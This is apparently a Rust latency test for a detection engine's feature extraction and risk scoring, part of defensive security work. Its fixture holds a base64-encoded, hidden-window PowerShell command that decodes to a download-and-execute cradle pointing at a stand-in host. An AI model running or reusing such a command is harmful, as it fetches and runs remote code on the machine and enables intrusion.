//! Tier 1 latency budget: 20-feature extraction plus scoring must stay
//! inside the architecture p99 `< 1.0 ms` CPU gate.
//!
//! Release builds assert p99 `< 1.0 ms`. Debug CI runners log exact
//! p50/p95/p99 microseconds and enforce a wider bound so the gate stays
//! deterministic without hiding a real regression. Everything is offline:
//! no model download, no ONNX Runtime fetch, no network.

use inference::features::{FeatureWindow, MetricsWindow, ProcessWindow};
use inference::{extract_features, HeuristicScorer, RiskScorer, Tier1Scorer};
use std::time::Instant;

const ITERATIONS: usize = 1_200;
const WARMUP: usize = 64;
const RELEASE_P99_BUDGET_US: u128 = 1_000;
const DEBUG_P99_BUDGET_US: u128 = 10_000;

fn attack_window() -> FeatureWindow {
    FeatureWindow {
        process: ProcessWindow {
            image_name: Some("powershell.exe".into()),
            image_path: Some(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
            ),
            command_line: Some(
                "powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAHQAZQBzAHQALwBhACcAKQA=".into(),
            ),
            is_signed: Some(true),
            signer_name: Some("Microsoft Windows".into()),
            integrity_level: Some("medium".into()),
            lineage: vec![
                "explorer.exe".into(),
                "cmd.exe".into(),
                "powershell.exe".into(),
            ],
        },
        parent_image_name: Some("cmd.exe".into()),
        metrics_window_60s: Some(MetricsWindow {
            child_processes_spawned: 0.0,
            files_modified_count: 2.0,
            files_renamed_count: 0.0,
            avg_written_file_entropy: 3.1,
            unique_external_ips: 0.0,
        }),
        seen_in_7day_baseline: Some(false),
        domain_seen_in_baseline: Some(true),
        ..FeatureWindow::default()
    }
}

fn percentile_us(sorted: &[u128], pct: f64) -> u128 {
    if sorted.is_empty() {
        return 0;
    }
    let rank = ((pct / 100.0) * (sorted.len() as f64 - 1.0)).round() as usize;
    sorted[rank.min(sorted.len() - 1)]
}

#[test]
fn extract_and_tier1_score_stay_inside_latency_budget() {
    measure(Tier1Scorer::fallback());
}

/// Require explicit assets so a fallback can never pass as an ONNX benchmark.
#[test]
#[ignore = "requires local TIER1_ONNX_PATH and ORT_DYLIB_PATH"]
fn extract_and_onnx_score_stay_inside_latency_budget() {
    let model = std::env::var_os("TIER1_ONNX_PATH").expect("set TIER1_ONNX_PATH");
    let runtime = std::env::var_os("ORT_DYLIB_PATH").expect("set ORT_DYLIB_PATH");
    assert!(std::path::Path::new(&runtime).is_file());
    let scorer = Tier1Scorer::from_classifier_path(model).expect("load classifier");
    assert_eq!(scorer.backend_name(), "onnx");
    measure(scorer);
}

fn measure(mut tier1: Tier1Scorer) {
    let window = attack_window();
    let mut heuristic = HeuristicScorer;

    for _ in 0..WARMUP {
        let features = extract_features(&window);
        let _ = heuristic.score(&features).unwrap();
        let _ = tier1.score(&features).unwrap();
    }

    let mut samples = Vec::with_capacity(ITERATIONS);
    let mut last_score = None;
    for _ in 0..ITERATIONS {
        let started = Instant::now();
        let features = extract_features(&window);
        let score = tier1.score(&features).unwrap();
        samples.push(started.elapsed().as_micros());
        if let Some(previous) = last_score {
            let previous: f32 = previous;
            assert!(
                (score - previous).abs() < 1e-6,
                "Tier 1 score drifted: {previous} vs {score}"
            );
        }
        last_score = Some(score);
        assert!(score >= 0.80, "encoded PowerShell fixture scored {score}");
    }

    samples.sort_unstable();
    let p50 = percentile_us(&samples, 50.0);
    let p95 = percentile_us(&samples, 95.0);
    let p99 = percentile_us(&samples, 99.0);
    eprintln!(
        "403 Tier 1 {} extract+score latency over {ITERATIONS} iterations: p50={p50} us p95={p95} us p99={p99} us", tier1.backend_name()
    );

    let budget = if cfg!(debug_assertions) {
        DEBUG_P99_BUDGET_US
    } else {
        RELEASE_P99_BUDGET_US
    };
    assert!(
        p99 < budget,
        "Tier 1 p99 {p99} us exceeded {budget} us budget (debug={})",
        cfg!(debug_assertions)
    );
    if !cfg!(debug_assertions) {
        assert!(
            p99 < RELEASE_P99_BUDGET_US,
            "release Tier 1 p99 {p99} us must stay < 1.0 ms"
        );
    }
}

#[test]
#[ignore = "requires a synthetic classifier with adjacent Isolation Forest and local ORT"]
fn service_omits_diagnostics_without_changing_classifier_scores() {
    let model = std::env::var_os("TIER1_ONNX_PATH").expect("set TIER1_ONNX_PATH");
    let mut service = Tier1Scorer::load_default();
    assert_eq!(service.backend_name(), "onnx");
    let mut diagnostic = Tier1Scorer::from_model_path(model).unwrap();
    let features = extract_features(&attack_window());
    assert_eq!(service.anomaly_score(&features).unwrap(), None);
    let anomaly = diagnostic.anomaly_score(&features).unwrap().unwrap();
    assert!((0.0..=1.0).contains(&anomaly));
    assert_eq!(
        service.score(&features).unwrap(),
        diagnostic.score(&features).unwrap()
    );
}
